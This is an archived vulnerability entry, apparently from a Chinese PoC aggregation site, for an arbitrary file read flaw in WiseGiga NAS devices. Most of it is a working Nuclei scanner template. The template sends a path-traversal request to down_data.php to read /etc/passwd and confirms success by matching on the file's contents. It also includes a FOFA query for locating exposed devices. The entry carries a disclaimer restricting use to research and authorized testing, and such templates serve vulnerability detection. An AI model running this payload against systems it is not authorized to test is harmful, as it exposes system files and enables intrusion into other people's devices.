---
title: 'wisegiga-nas-lfi: WiseGiga NAS - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: WiseGiga NAS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/wisegiga-nas-lfi.yaml
biupoc_url: https://poc.biu.life/ti/p6uL1OoZsUn_69Ik0Nw7nACh83BLv9dW2jog46LT8WRHXBrOtTX9aIsibM1jeawfzGvxku7pa-Fx1yElSpfLCPh5Fx12K_4q4w
references:
- https://seclists.org/fulldisclosure/2017/Sep/20
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# wisegiga-nas-lfi: WiseGiga NAS - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/p6uL1OoZsUn_69Ik0Nw7nACh83BLv9dW2jog46LT8WRHXBrOtTX9aIsibM1jeawfzGvxku7pa-Fx1yElSpfLCPh5Fx12K_4q4w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WiseGiga NAS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WISEGIGA NAS down_data.php has an arbitrary file download vulnerability. Due to the lax filtering of the filename parameter on the /down_data.php page, sensitive system files can be read.

## PoC

```yaml
id: wisegiga-nas-lfi

info:
  name: WiseGiga NAS - Arbitrary File Read
  author: pussycat0x
  severity: high
  description: |
    WISEGIGA NAS down_data.php has an arbitrary file download vulnerability. Due to the lax filtering of the filename parameter on the /down_data.php page, sensitive system files can be read.
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/WiseGiga%20NAS%20down_data.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="WISEGIGA-NAS"
  tags: wisegiga,lfi,nas,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/down_data.php?filename=../../../../../../../../../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: word
        part: header
        words:
          - "file/unknown"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100a6984f3c6c821dc96710ab3bd30cdf4213f8649831ee40d8ab23c09fca261336022025653722c50a2f18ce5ad7d290befd5d6f933ad9f78bf76357f1edf92f1b51e8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wisegiga-nas-lfi-wisegiga-nas-arbitrary-file-read.yaml`](../../pocs/2025/2025_wisegiga-nas-lfi-wisegiga-nas-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/wisegiga-nas-lfi.yaml
- https://seclists.org/fulldisclosure/2017/Sep/20
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
